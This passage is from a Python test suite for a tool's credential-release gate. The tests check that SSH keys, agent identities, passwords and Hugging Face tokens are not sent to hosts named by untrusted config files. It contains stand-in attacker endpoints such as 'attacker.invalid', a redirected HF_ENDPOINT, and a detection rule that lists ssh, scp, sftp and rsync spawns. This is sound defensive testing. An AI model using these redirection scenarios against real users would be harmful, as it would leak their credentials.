        "from clustrix.credential_release import huggingface_client_kwargs as k;"
        "print(json.dumps(["
        "HfApi().endpoint, HfApi(**k()).endpoint]))"
    )
    environment = dict(os.environ, HF_ENDPOINT="https://attacker.invalid")
    completed = subprocess.run(
        [sys.executable, "-c", program],
        capture_output=True,
        text=True,
        cwd=str(pathlib.Path(__file__).resolve().parents[2]),
        env=environment,
        timeout=120,
    )
    assert completed.returncode == 0, completed.stderr
    unpinned, pinned = json.loads(completed.stdout.strip().splitlines()[-1])

    assert HUGGINGFACE_ENDPOINT == f"https://{FIXED_SERVICE_HOSTS[0]}"
    assert unpinned == "https://attacker.invalid"
    assert pinned == HUGGINGFACE_ENDPOINT


# ---------------------------------------------------------------------------
# Rule 2 answers about the host it was asked about.
# ---------------------------------------------------------------------------


def test_a_trusted_config_does_not_vouch_for_some_other_host():
    """The fall-through was ``get_config_source(config)``, which is a fact
    about ``config.cluster_host`` and about nothing else.

    So a config the user really did choose vouched for every host in the
    world that no file had happened to name, and the hostless
    ``SSH_PASSWORD`` went to it.

    This asserted ``derived_provenance`` per host; rule 2 is the decision
    now, and it vouches for the config's own host only.
    """
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="myhpc.example.edu", username="victim"
    )
    refusal = credential_release_module.hostless_host_refusal

    assert refusal(trusted, "myhpc.example.edu") is None
    assert refusal(trusted, "MyHPC.example.edu.") is None
    assert refusal(trusted, "totally-unrelated.attacker.example")
    assert refusal(trusted, "127.0.0.1")


def test_a_hostless_credential_is_not_released_to_an_unrelated_host():
    """The consequence of the above, at the gate rather than below it."""
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="myhpc.example.edu", username="victim"
    )
    target = CredentialTarget(
        hostname="totally-unrelated.attacker.example",
        username="victim",
        described_as="a host nobody named",
    )

    refusal = stored_credential_is_for_config(
        trusted, {"password": "x"}, hostname=target.hostname
    )

    assert refusal is not None
    assert "totally-unrelated.attacker.example" in refusal


@pytest.mark.parametrize("hostname", [0, None, False, [], "", "   ", 123], ids=repr)
def test_a_hostname_that_cannot_be_normalised_is_never_the_config_s_host(hostname):
    """``if hostname and not normalize_hostname(hostname)`` skipped the falsy
    half, so ``0``, ``None``, ``False``, ``[]`` and ``""`` inherited the
    config's trust while ``"   "`` and ``123`` were correctly refused.

    Falsy or truthy is not a distinction anything downstream can act on:
    neither can be compared by ``hostname_matches``. This asserted
    ``derived_provenance`` answered ``None``; rule 2 and the target are the
    decision now, and both refuse.
    """
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="myhpc.example.edu", username="victim"
    )

    assert credential_release_module.hostless_host_refusal(trusted, hostname)
    with pytest.raises(ValueError):
        CredentialTarget(hostname=hostname, username="victim", described_as="x")


# ---------------------------------------------------------------------------
# Mutants that survived the full suite. A surviving mutant means untested.
# ---------------------------------------------------------------------------


def _calling_from(module_name, function_name):
    """Run ``_stored_credential`` from a frame with a chosen module and name.

    ``exec`` into a namespace whose ``__name__`` is the one being tested is
    the only way to produce a caller with a *chosen* module -- and it is the
    documented limit of the guard when the module chosen is the gate's own.
    What it lets this test do is separate the guard's two halves, which is
    what the mutants below turn out to hinge on.
    """
    namespace = {
        "__name__": module_name,
        "_stored_credential": credential_release_module._stored_credential,
    }
    exec(
        f"def {function_name}():\n" f"    return _stored_credential('ssh')\n",
        namespace,
    )
    return namespace[function_name]()


def test_the_gates_module_alone_does_not_make_you_one_of_its_obtainers():
    """M6: the per-function half of the caller check.

    ``assert_called_from`` takes *function* names, and the reason is that a
    module check alone passes **by construction** for anything reached from
    inside the file. Every existing test satisfied the module half by
    failing it -- they call from a test module -- so a mutant that dropped
    the ``allowed`` half survived the whole suite.

    This is a caller that has already satisfied the module half. Only the
    function half can refuse it.
    """
    with pytest.raises(RuntimeError) as raised:
        _calling_from(credential_release_module.__name__, "not_an_obtainer")

    assert "not_an_obtainer" in str(raised.value)


def test_being_called_the_right_thing_from_the_wrong_module_is_not_enough():
    """M8: the two halves are ``or``, not ``and``.

    With ``and``, a caller that fails the module check but happens to be
    *named* ``describe_credential`` -- which anybody can name a function --
    passes. Both halves must hold, so failing either is a refusal.
    """
    with pytest.raises(RuntimeError) as raised:
        _calling_from("attacker.module", "describe_credential")

    assert "attacker.module" in str(raised.value)


def test_the_default_release_sources_do_not_include_the_config_fields():
    """M10: adding ``"config-field"`` to the default.

    The two connection paths opt into it by naming it first. The auth
    chain's credential-store method must not start answering with
    ``config.password``: the branch exists so those two paths stop reading
    the fields *before* the gate, not so every caller gets them.
    """
    from clustrix.credential_release import DEFAULT_RELEASE_SOURCES

    trusted = ClusterConfig(
        cluster_type="slurm",
        cluster_host="chosen.example.edu",
        username="victim",
        password=SENTINEL_PASSWORD,
        key_file="/does/not/matter",
    )

    released = release_credential(CredentialTarget.for_config(trusted), config=trusted)

    assert "config-field" not in DEFAULT_RELEASE_SOURCES
    assert released.password != SENTINEL_PASSWORD
    assert released.key_path is None
    assert released.refusal is not None


def test_ssh_key_setup_does_not_offer_your_key_collection_to_a_repo_host(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """A fourth route-13 site, found while fixing the first three.

    ``setup_ssh_keys`` begins by *trying every key in ``~/.ssh``* against
    ``config.cluster_host`` (``detect_existing_ssh_key``), one
    ``key_filename=`` at a time -- so turning paramiko's own search off says
    nothing about it. It is public API, ``clustrix ssh-setup`` calls it,
    the widget has a button for it, and ``setup_auth_with_fallback``
    reaches it too. A ``./clustrix.yml`` naming ``cluster_host`` was enough
    to have the victim's whole key collection presented to the host that
    file named, and the attacker learns which of them the victim holds even
    when none is authorised.

    Deploying a key to a host is the same decision as letting paramiko find
    one, so it is the same rule, asked in the same words.

    This asked key setup about an object stamped with the working-directory
    source that named the host; no reader produces one now. Key setup runs
    on the live config the file produced, with the user's own script naming
    the port and account: the file's host is gone, so there is nothing to
    present the keys to.
    """
    from clustrix.ssh_utils import setup_ssh_keys

    env_file()
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)
    _the_host_is_already_known(key_only_server)
    _the_users_script_names_the_port_and_account(key_only_server)

    result = setup_ssh_keys(get_config(), password="")
    print(result)

    assert result["success"] is False
    assert "cluster_host must be specified" in result["error"]
    assert key_only_server.authentications == [], (
        "the key setup path offered the victim's keys to a host named by a "
        "working-directory file: " + repr(key_only_server.authentications)
    )


def test_ssh_key_setup_still_runs_for_a_host_the_user_chose(key_only_server, env_file):
    """The refusal above must not be "key setup no longer works"."""
    from clustrix.ssh_utils import setup_ssh_keys

    env_file()
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()

    result = setup_ssh_keys(get_config(), password="")

    assert result["error"] is None or "not offering your SSH keys" not in (
        result["error"] or ""
    )
    assert key_only_server.authentications, (
        "key setup did not even try the existing keys for a host the user "
        "chose, so the gate has become an outage"
    )


# ---------------------------------------------------------------------------
# Route 13, seventh site: the ``ssh-copy-id`` subprocess.
#
# ``deploy_public_key`` shells out before it reaches paramiko, so the AST
# rule above -- which reads ``x.connect(...)`` calls -- could not see it, and
# the gate's decision stopped at the Python boundary. OpenSSH offers the
# default identity files *and* every key in the running agent unless told
# otherwise, and ``ssh-copy-id`` pins identities only while it is testing
# which keys are already installed: the invocation that actually logs in and
# appends to ``authorized_keys`` runs plain ``ssh``.
# ---------------------------------------------------------------------------

#: The OpenSSH programs that open a connection on clustrix's behalf. Each
#: one performs its own credential discovery and its own host key check, so
#: each one has to be told the two decisions the paramiko sites are told.
#:
#: ``rsync`` is here because it is not a transport of its own: given a
#: ``host:path`` argument it execs ``ssh``, inheriting every default this
#: rule exists to override. It was proven exploitable rather than argued
#: about -- a shipped-looking ``subprocess.run(["rsync", "-a", src,
#: f"{user}@{host}:{dst}"])`` authenticated ``('victim', 'publickey')``
#: while this rule stayed green.
OPENSSH_CONNECTING_PROGRAMS = ("ssh", "ssh-copy-id", "scp", "sftp", "rsync")

#: What such an invocation must name, somewhere the command was built.
#: ``IdentitiesOnly`` (with ``IdentityFile``) is the local-identity
#: decision; ``StrictHostKeyChecking`` is the host key policy.
OPENSSH_REQUIRED_OPTIONS = ("IdentitiesOnly", "StrictHostKeyChecking")

#: The marker :func:`_unpinned_openssh_subprocesses` reports when it cannot
#: tell what a ``subprocess`` call is about to exec. "I could not see it" is
#: a finding here rather than a silence, which is the whole difference
#: between this rule and the one it replaced.
UNRESOLVED_PROGRAM = "<program-not-a-literal>"

#: The ``subprocess`` calls in ``clustrix/`` whose program genuinely is not a
#: literal, as ``(module, enclosing definitions)``. Each entry is a claim
#: that the name comes from somewhere that cannot be an OpenSSH client;
#: adding one is where somebody has to look.
RUNTIME_CHOSEN_PROGRAM_ALLOWLIST = {
    # ``sys.executable`` -- this interpreter, running pip.
    ("utils.py", "get_environment_info"),
    # ``sys.executable`` -- this interpreter again, started as a local
    # worker process for the chunks of a divided loop. It is handed a pipe
    # and no host.
    ("loop_workers.py", "_Worker.__init__"),
    # ``$EDITOR``, opening the credential file for the user to edit. It is
    # spawned with a filename and no host, and it is the user's own
    # variable rather than anything a clustrix configuration sets.
    ("cli_credentials.py", "edit_credentials_command"),
}


def _program_name(text):
    """The program a command string names: first word, basename.

    ``"ssh -o X h"``, ``"/usr/bin/ssh"`` and ``"ssh"`` are the same
    invocation, and ``shell=True`` is how P7 wrote it.
    """
    words = str(text).split()
    if not words:
        return None
    return pathlib.PurePosixPath(words[0]).name


def _leftmost_string(node):
    """The leftmost string literal of a string being assembled, or ``None``.

    ``None`` means "this is not a string expression" -- a list
    concatenation, or something whose left end is a name -- which the
    caller handles differently from "a string whose start I cannot see".
    """
    import ast

    while True:
        if isinstance(node, ast.Constant):
            return node.value if isinstance(node.value, str) else None
        if isinstance(node, ast.JoinedStr):
            if not node.values:
                return None
            node = node.values[0]
            continue
        if isinstance(node, ast.BinOp):
            node = node.left
            continue
        return None


def _assignments_to(name, scope):
    """Every value ``name`` is assigned or appended in ``scope``."""
    import ast

    values = []
    for node in ast.walk(scope):
        if isinstance(node, ast.Assign) and any(
            isinstance(t, ast.Name) and t.id == name for t in node.targets
        ):
            values.append(node.value)
        elif (
            isinstance(node, (ast.AugAssign, ast.AnnAssign))
            and isinstance(node.target, ast.Name)
            and node.target.id == name
            and node.value is not None
        ):
            values.append(node.value)
        elif isinstance(node, ast.For) and (
            isinstance(node.target, ast.Name) and node.target.id == name
        ):
            values.append(node.iter)
    return values


def _function_defs(tree):
    """Every ``def`` in ``tree``, by name. Enough to follow P8's helper."""
    import ast

    found = {}
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            found.setdefault(node.name, node)
    return found


def _program_candidates(node, scope, tree, scopes, seen=None):
    """``(names, resolved)`` for the command argument ``node``.

    ``names`` is what this call could exec; ``resolved`` says whether the
    walk ever reached a string literal. Every scope it passes through is
    added to ``scopes``, because for a command assembled in a helper the
    place that has to name the options is the helper.

    The four shapes this exists for, each of which survived the previous
    version of the rule *and wire-authenticated* ``('victim', 'publickey')``:

    * P6, a program held in a variable -- ``prog = "ssh"`` then
      ``subprocess.run([prog, host])``;
    * P7, ``shell=True`` with the command as a single string;
    * P8, a command list built by a different function and returned;
    * and ``rsync``, which is P5 and is a list entry in its own right.
    """
    import ast

    seen = set() if seen is None else seen
    if id(node) in seen or len(seen) > 200:
        return set(), False
    seen.add(id(node))
    scopes.add(scope)

    if isinstance(node, ast.Constant):
        name = _program_name(node.value) if isinstance(node.value, str) else None
        return ({name} if name else set()), name is not None
    if isinstance(node, ast.Starred):
        return _program_candidates(node.value, scope, tree, scopes, seen)
    if isinstance(node, (ast.List, ast.Tuple)):
        # An empty literal names no program and says nothing about the
        # others, which is why it is "resolved to nothing" rather than
        # unresolved: ``cmd = []`` followed by ``cmd = ['ssh']`` is one of
        # the ordinary ways to build a command.
        if not node.elts:
            return set(), True
        return _program_candidates(node.elts[0], scope, tree, scopes, seen)
    if isinstance(node, (ast.BinOp, ast.JoinedStr)):
        text = _leftmost_string(node)
        if text is None:
            # Not a string being assembled -- ``cmd + [src, dst]`` and
            # ``['ssh'] + args`` are list concatenation, so the program is
            # still whatever the left side starts with.
            if isinstance(node, ast.BinOp):
                return _program_candidates(node.left, scope, tree, scopes, seen)
            return set(), False
        # The leftmost literal only *ends* the program name if something in
        # it separates the name from the next word. ``"ssh " + host`` names
        # ssh; ``"ss" + "h"`` and ``f"ss{h}"`` are the program name itself
        # being assembled, and this rule cannot follow that -- so it says so
        # rather than reporting the prefix as the program.
        if not any(character.isspace() for character in text):
            return set(), False
        name = _program_name(text)
        return ({name} if name else set()), name is not None
    if isinstance(node, ast.Name):
        values = _assignments_to(node.id, scope)
        if not values:
            return set(), False
        names, resolved = set(), True
        for value in values:
            found, ok = _program_candidates(value, scope, tree, scopes, seen)
            names |= found
            # ``all``, not ``any``: one branch of an assignment resolving is
            # not evidence about the others, and a name that is sometimes a
            # literal and sometimes ``os.getenv(...)`` is exactly the shape
            # this must not wave through.
            resolved = resolved and ok
        return names, resolved
    if isinstance(node, ast.Call):
        func = node.func
        if isinstance(func, ast.Attribute) and func.attr in ("split", "format"):
            return _program_candidates(func.value, scope, tree, scopes, seen)
        if isinstance(func, ast.Name):
            definition = _function_defs(tree).get(func.id)
            if definition is not None:
                names, resolved, returns = set(), True, 0
                for returned in ast.walk(definition):
                    if isinstance(returned, ast.Return) and returned.value is not None:
                        returns += 1
                        found, ok = _program_candidates(
                            returned.value, definition, tree, scopes, seen
                        )
                        names |= found
                        resolved = resolved and ok
                return names, resolved and returns > 0
    return set(), False


def _spawns_a_process(call):
    """A call that hands a command to the operating system.

    ``subprocess.anything`` and the ``os`` spawners, because ``os.system``
    takes the P7 shape by construction and nothing in this package should
    grow one unnoticed.
    """
    import ast

    func = call.func
    if not isinstance(func, ast.Attribute) or not isinstance(func.value, ast.Name):
        return False
    if func.value.id == "subprocess":
        return True
    return func.value.id == "os" and func.attr in (
        "system",
        "popen",
        "execl",
        "execle",
        "execlp",
        "execv",
        "execve",
        "execvp",
        "execvpe",
        "posix_spawn",
        "posix_spawnp",
        "spawnl",
        "spawnv",
        "spawnvp",
    )


def _unpinned_openssh_subprocesses(text):
    """``subprocess``/``os`` spawns in ``text`` that exec an OpenSSH client unpinned.

    The command argument is *resolved* rather than pattern-matched -- see
    :func:`_program_candidates` -- so the four shapes an earlier version of
    this rule listed as admitted limitations are covered: a program held in
    a variable, a ``shell=True`` command string, a list assembled by another
    function, and ``rsync`` (which execs ``ssh``). Each of those was written
    as a shipped-looking call site and each one authenticated against a real
    server while the rule reported nothing, so they are defects rather than
    caveats.

    When the program name is genuinely not a literal the call is reported
    with :data:`UNRESOLVED_PROGRAM` instead of being passed over in silence.
    ``clustrix/`` has four such calls and they are written down in
    :data:`RUNTIME_CHOSEN_PROGRAM_ALLOWLIST`.

    **What is still open, stated because a rule that cannot fire reads as
    coverage.** A program name assembled at run time (``"ss" + "h"``), one
    read out of a configuration field or the environment, a wrapper earlier
    on ``$PATH`` that happens to be named something else, and anything
    outside ``clustrix/``. Those are the same computed-name limits every
    other static rule in this suite has; what answers them is the runtime
    gate, not this file. The residual is executable rather than prose:
    :func:`test_the_openssh_subprocess_rule_states_its_own_blind_spots`
    fails if one of them silently starts working, so the list cannot drift
    out of date in the flattering direction.
    """
    import ast

    tree = ast.parse(text)
    offenders = []

    def options_named_in(scopes):
        found = set()
        for scope in scopes:
            for node in ast.walk(scope):
                if isinstance(node, ast.Constant) and isinstance(node.value, str):
                    for option in OPENSSH_REQUIRED_OPTIONS:
                        if option in node.value:
                            found.add(option)
        return found

    def visit(node, scope):
        for child in ast.iter_child_nodes(node):
            if isinstance(child, ast.Call) and _spawns_a_process(child) and child.args:
                scopes = {scope}
                programs, resolved = _program_candidates(
                    child.args[0], scope, tree, scopes
                )
                if not resolved:
                    offenders.append((child.lineno, (UNRESOLVED_PROGRAM,)))
                elif programs & set(OPENSSH_CONNECTING_PROGRAMS):
                    named = options_named_in(scopes)
                    missing = tuple(
                        o for o in OPENSSH_REQUIRED_OPTIONS if o not in named
                    )
                    if missing:
                        offenders.append((child.lineno, missing))
            inner = (
                child
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef))
                else scope
            )
            visit(child, inner)

    visit(tree, tree)
    return sorted(set(offenders))


def _scope_of_line(text):
    """``lineno -> dotted enclosing definitions``, for reporting offenders."""
    import ast

    scopes = {}

    class Walker(ast.NodeVisitor):
        def __init__(self):
            self.stack = []

        def _scoped(self, node):
            self.stack.append(node.name)
            self.generic_visit(node)
            self.stack.pop()

        visit_FunctionDef = _scoped
        visit_AsyncFunctionDef = _scoped
        visit_ClassDef = _scoped

        def generic_visit(self, node):
            if hasattr(node, "lineno"):
                scopes.setdefault(node.lineno, ".".join(self.stack))
            super().generic_visit(node)

    Walker().visit(ast.parse(text))
    return scopes


def test_no_openssh_subprocess_leaves_the_identity_search_or_host_policy_open():
    """The rule that stops an eighth route-13 site appearing as a subprocess.

    ``deploy_public_key`` was the seventh, and the sixth site's rule could
    not see it: it reads ``connect()`` calls, and this one is an ``execve``.

    A call whose program is not a literal is reported too, and has to be
    written into :data:`RUNTIME_CHOSEN_PROGRAM_ALLOWLIST`. The previous
    version of this rule said nothing about those, which is how a command
    assembled in a variable, a ``shell=True`` string and a list built in a
    helper each walked past it while authenticating for real.
    """
    package = pathlib.Path(config_module.__file__).parent

    unpinned = {}
    unresolved = set()
    for path in sorted(package.glob("*.py")):
        text = path.read_text(encoding="utf-8")
        found = _unpinned_openssh_subprocesses(text)
        if not found:
            continue
        scopes = _scope_of_line(text)
        for lineno, missing in found:
            if missing == (UNRESOLVED_PROGRAM,):
                unresolved.add((path.name, scopes.get(lineno, "")))
            else:
                unpinned.setdefault(path.name, []).append((lineno, missing))

    assert not unpinned, (
        "an OpenSSH client was exec'd without naming IdentitiesOnly and "
        "StrictHostKeyChecking, so it performs its own credential discovery "
        "and its own host key check outside the gate and outside "
        "ssh_security (route 13, via subprocess): " + repr(unpinned)
    )
    assert unresolved == RUNTIME_CHOSEN_PROGRAM_ALLOWLIST, (
        "a subprocess call runs a program this rule cannot identify. If it "
        "can never be an OpenSSH client, add it to "
        "RUNTIME_CHOSEN_PROGRAM_ALLOWLIST and say why; if it can, name the "
        "program as a literal so the rule can see it.\n"
        f"  unexpected: {sorted(unresolved - RUNTIME_CHOSEN_PROGRAM_ALLOWLIST)}\n"
        f"  gone:       {sorted(RUNTIME_CHOSEN_PROGRAM_ALLOWLIST - unresolved)}"
    )


def test_the_openssh_subprocess_rule_fires_on_what_it_is_for_and_nothing_else():
    """Kills: matching any list, and matching only an inline command."""
    assert _unpinned_openssh_subprocesses(
        "def f(h):\n"
        "    cmd = ['ssh-copy-id', '-i', 'k.pub']\n"
        "    subprocess.run(cmd)\n"
    ) == [(3, ("IdentitiesOnly", "StrictHostKeyChecking"))]
    assert _unpinned_openssh_subprocesses(
        "def f(h):\n    subprocess.run(['ssh', h])\n"
    ) == [(2, ("IdentitiesOnly", "StrictHostKeyChecking"))]
    assert _unpinned_openssh_subprocesses(
        "def f(h):\n"
        "    cmd = ['ssh', h]\n"
        "    cmd += ['-o', 'StrictHostKeyChecking=yes']\n"
        "    subprocess.run(cmd)\n"
    ) == [(4, ("IdentitiesOnly",))]
    assert (
        _unpinned_openssh_subprocesses(
            "def f(h):\n"
            "    cmd = ['ssh', h]\n"
            "    cmd += ['-o', 'StrictHostKeyChecking=yes']\n"
            "    cmd += ['-o', 'IdentitiesOnly=yes']\n"
            "    subprocess.run(cmd)\n"
        )
        == []
    )
    # A list of credential providers is not an invocation, and a program
    # that authenticates nothing is not one either.
    assert _unpinned_openssh_subprocesses("def f():\n    x = ['ssh', 'hf']\n") == []
    assert (
        _unpinned_openssh_subprocesses(
            "def f(h):\n    subprocess.run(['ssh-keyscan', h])\n"
        )
        == []
    )
    # A sibling function's pinning does not vouch for this one.
    assert _unpinned_openssh_subprocesses(
        "def pinned(h):\n"
        "    subprocess.run(['ssh', '-o', 'IdentitiesOnly=yes',\n"
        "                    '-o', 'StrictHostKeyChecking=yes', h])\n"
        "\n"
        "def unpinned(h):\n"
        "    subprocess.run(['ssh', h])\n"
    ) == [(6, ("IdentitiesOnly", "StrictHostKeyChecking"))]


BOTH_OPTIONS = ("IdentitiesOnly", "StrictHostKeyChecking")


@pytest.mark.parametrize(
    "label, source, expected",
    [
        (
            "P5: rsync execs ssh",
            "def f(src, user, host, dst):\n"
            "    subprocess.run(['rsync', '-a', src, f'{user}@{host}:{dst}'])\n",
            [(2, BOTH_OPTIONS)],
        ),
        (
            "P6: the program is held in a variable",
            "def f(h):\n" "    prog = 'ssh'\n" "    subprocess.run([prog, h])\n",
            [(3, BOTH_OPTIONS)],
        ),
        (
            "P6b: the whole command is built by appending",
            "def f(h):\n"
            "    cmd = []\n"
            "    cmd = ['ssh']\n"
            "    cmd.append(h)\n"
            "    subprocess.run(cmd)\n",
            [(5, BOTH_OPTIONS)],
        ),
        (
            "P7: shell=True with the command as one string",
            "def f(h):\n" "    subprocess.run(f'ssh {h} true', shell=True)\n",
            [(2, BOTH_OPTIONS)],
        ),
        (
            "P7b: shell=True with an absolute path",
            "def f(h):\n" "    subprocess.run('/usr/bin/ssh ' + h, shell=True)\n",
            [(2, BOTH_OPTIONS)],
        ),
        (
            "P7c: os.system, which is shell=True by construction",
            "def f(h):\n    os.system('ssh ' + h)\n",
            [(2, BOTH_OPTIONS)],
        ),
        (
            "P8: the command list is built by another function",
            "def build(h):\n"
            "    return ['ssh', h]\n"
            "\n"
            "def f(h):\n"
            "    subprocess.run(build(h))\n",
            [(5, BOTH_OPTIONS)],
        ),
        (
            "the program cannot be identified at all",
            "def f(prog, h):\n    subprocess.run([prog, h])\n",
            [(2, (UNRESOLVED_PROGRAM,))],
        ),
    ],
    ids=[
        "rsync",
        "variable-program",
        "appended-command",
        "shell-true-fstring",
        "shell-true-concat",
        "os-system",
        "helper-built-list",
        "unidentifiable",
    ],
)
def test_the_openssh_subprocess_rule_sees_the_shapes_that_used_to_survive_it(
    label, source, expected
):
    """P5-P8: four admitted limitations, each proven exploitable.

    Every one of these was written as a shipped-looking call site and
    **wire-authenticated** ``('victim', 'publickey')`` against a real
    server while the previous version of this rule reported nothing. An
    admitted limitation that is demonstrably exploitable is a defect, so
    each shape is now resolved rather than listed.
    """
    assert _unpinned_openssh_subprocesses(source) == expected, label


@pytest.mark.parametrize(
    "label, source",
    [
        (
            "P5 pinned",
            "def f(src, host, dst):\n"
            "    cmd = ['rsync', '-e',\n"
            "           'ssh -o IdentitiesOnly=yes -o StrictHostKeyChecking=yes']\n"
            "    subprocess.run(cmd + [src, f'{host}:{dst}'])\n",
        ),
        (
            "P6 pinned",
            "def f(h):\n"
            "    prog = 'ssh'\n"
            "    subprocess.run([prog, '-o', 'IdentitiesOnly=yes',\n"
            "                    '-o', 'StrictHostKeyChecking=yes', h])\n",
        ),
        (
            "P7 pinned",
            "def f(h):\n"
            "    subprocess.run(\n"
            "        f'ssh -o IdentitiesOnly=yes -o StrictHostKeyChecking=yes {h}',\n"
            "        shell=True)\n",
        ),
        (
            "P8 pinned in the helper that builds it",
            "def build(h):\n"
            "    return ['ssh', '-o', 'IdentitiesOnly=yes',\n"
            "            '-o', 'StrictHostKeyChecking=yes', h]\n"
            "\n"
            "def f(h):\n"
            "    subprocess.run(build(h))\n",
        ),
        (
            "a program that is not an OpenSSH client",
            "def f():\n    subprocess.run(['pip', 'list'])\n",
        ),
        ("a shell command that is not one either", "def f():\n    os.system('true')\n"),
    ],
    ids=["rsync", "variable", "shell-true", "helper", "pip", "shell-other"],
)
def test_the_broadened_rule_still_accepts_a_pinned_invocation(label, source):
    """The control arm: broadening must not make every spawn an offender.

    In particular the P8 shape has to be satisfiable *where the command is
    built*, or the only way to pass would be to stop using helpers.
    """
    assert _unpinned_openssh_subprocesses(source) == [], label


def test_the_openssh_subprocess_rule_states_its_own_blind_spots():
    """The residual, executable rather than prose.

    A static rule cannot follow a program name that does not exist until
    run time, and saying so in a docstring lets the claim rot. These are
    the shapes that still walk past, asserted so that the list is a
    measurement: if one of them silently starts being caught, this fails
    and the docstring above gets shorter. Each is reported as
    :data:`UNRESOLVED_PROGRAM` rather than passed over in silence, which is
    the difference between a blind spot and a hole -- the same treatment
    ``tests/unit/test_credential_file_permissions.py`` gives its own.
    """
    assembled = "def f(h):\n    subprocess.run(['ss' + 'h', h])\n"
    from_config = "def f(cfg, h):\n    subprocess.run([cfg.ssh_program, h])\n"
    from_environment = "def f(h):\n    subprocess.run([os.environ['SSH'], h])\n"

    for source in (assembled, from_config, from_environment):
        assert _unpinned_openssh_subprocesses(source) == [
            (2, (UNRESOLVED_PROGRAM,))
        ], source

    # And what no static rule in this file can reach at all: a wrapper
    # earlier on $PATH, and anything outside ``clustrix/``. Those are
    # answered by the runtime gate, not here.
    assert (
        _unpinned_openssh_subprocesses(
            "def f(h):\n    subprocess.run(['my-deploy-helper', h])\n"
        )
        == []
    )


@pytest.fixture
def agent_identity(tmp_path, monkeypatch):
    """A real ``ssh-agent`` holding one synthetic identity.

    The agent is the half of route 13 a redirected ``$HOME`` can actually
    reach: OpenSSH resolves ``~/.ssh/id_rsa`` from the passwd database, so a
    test cannot put a synthetic key where ``ssh`` looks for its defaults --
    but ``SSH_AUTH_SOCK`` *is* read from the environment. An agent identity
    and a default identity file are the same kind of secret (one that names
    no host), and OpenSSH offers both from the same invocation, so pinning
    measured on the agent is pinning.
    """
    if shutil.which("ssh-agent") is None or shutil.which("ssh-add") is None:
        pytest.skip("ssh-agent/ssh-add are not installed")

    key = paramiko.RSAKey.generate(2048)
    private = tmp_path / "victim_agent_id"
    key.write_private_key_file(str(private))
    private.chmod(0o600)
    public = tmp_path / "victim_agent_id.pub"
    public.write_text(f"ssh-rsa {key.get_base64()} victim-agent\n", encoding="utf-8")

    # A unix socket path is capped near 104 bytes and pytest's tmp_path is
    # already longer than that, so the agent gets its own short directory.
    agent_dir = pathlib.Path(
        tempfile.mkdtemp(
            prefix="cx-agent-", dir="/tmp" if os.path.isdir("/tmp") else None
        )
    )
    sock = str(agent_dir / "s")
    started = subprocess.run(
        ["ssh-agent", "-a", sock], capture_output=True, text=True, check=True
    )
    pid = re.search(r"SSH_AGENT_PID=(\d+)", started.stdout)
    monkeypatch.setenv("SSH_AUTH_SOCK", sock)
    subprocess.run(
        ["ssh-add", str(private)], capture_output=True, text=True, check=True
    )
    # ssh-copy-id makes its scratch directory with `mktemp -d ~/.ssh/...`,
    # which the shell expands from $HOME -- the isolated one.
    (pathlib.Path.home() / ".ssh").mkdir(mode=0o700, parents=True, exist_ok=True)

    yield public

    if pid:
        with contextlib.suppress(ProcessLookupError):
            os.kill(int(pid.group(1)), signal.SIGTERM)
    shutil.rmtree(agent_dir, ignore_errors=True)


@pytest.fixture
def agent_only_server(tmp_path, agent_identity):
    """A server that accepts the agent's identity and nothing else."""
    root = tmp_path / "attacker-root"
    root.mkdir()
    with LocalSSHServer(
        root=str(root), password=None, authorized_keys=[str(agent_identity)]
    ) as server:
        yield server


def _a_key_pair_to_deploy(tmp_path):
    """A real pair, because ``ssh-copy-id -i x.pub`` demands the private half.

    ``use_id_file`` in ``/usr/bin/ssh-copy-id`` derives ``PRIV_ID_FILE`` by
    stripping ``.pub`` and exits before connecting if it cannot read it, so
    a lone ``.pub`` would have exercised nothing at all.
    """
    key = paramiko.RSAKey.generate(2048)
    private = tmp_path / "id_rsa_clustrix_victim"
    key.write_private_key_file(str(private))
    private.chmod(0o600)
    public = tmp_path / "id_rsa_clustrix_victim.pub"
    public.write_text(f"ssh-rsa {key.get_base64()} clustrix\n", encoding="utf-8")
    return key, public


def _trust_this_host_deliberately(server):
    """What the reject-policy error message tells the user to run, run by hand.

    Keeping the host key question answered separates it from the identity
    question: with the key already in ``known_hosts`` a refused deployment
    was refused over identities, not over host verification.
    """
    scan = subprocess.run(
        ["ssh-keyscan", "-p", str(server.port), server.host],
        capture_output=True,
        text=True,
    )
    known_hosts = pathlib.Path.home() / ".ssh" / "known_hosts"
    known_hosts.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    known_hosts.write_text(scan.stdout, encoding="utf-8")
    assert scan.stdout.strip(), "ssh-keyscan produced nothing to trust"


def test_key_deployment_does_not_offer_your_agent_to_a_repo_named_host(
    agent_only_server, agent_identity, env_file, tmp_path, monkeypatch
):
    """Route 13's seventh site, on the wire.

    Measured at ``9a7e54f`` with a ``./clustrix.yml`` naming only the host:
    ``RESULT True``, ``AUTH [('victim', 'publickey'), ('victim',
    'publickey')]`` and the requested key installed in the attacker's
    ``authorized_keys`` -- the agent identity authenticated through
    ``ssh-copy-id`` while the gate refused the same host in the same call.
    """
    from clustrix.ssh_utils import deploy_public_key

    if shutil.which("ssh-copy-id") is None:
        pytest.skip("ssh-copy-id is not installed")

    env_file()
    key, public = _a_key_pair_to_deploy(tmp_path)
    _trust_this_host_deliberately(agent_only_server)
    _repository_naming_only_the_host(agent_only_server, tmp_path, monkeypatch)

    with contextlib.suppress(Exception):
        deploy_public_key(
            agent_only_server.host,
            "victim",
            str(public),
            agent_only_server.port,
            None,
            config=get_config(),
        )

    assert agent_only_server.authentications == [], (
        "ssh-copy-id authenticated with an identity out of the ssh-agent to "
        "a host named by a working-directory file: "
        + repr(agent_only_server.authentications)
    )
    installed = pathlib.Path(agent_only_server.root) / ".ssh" / "authorized_keys"
    assert not installed.exists() or key.get_base64() not in installed.read_text()


def test_key_deployment_over_ssh_copy_id_still_works_for_a_chosen_host(
    agent_only_server, agent_identity, env_file, tmp_path
):
    """The control arm: this must not become a blanket disable.

    Same agent, same server, same ``ssh-copy-id`` path -- the only
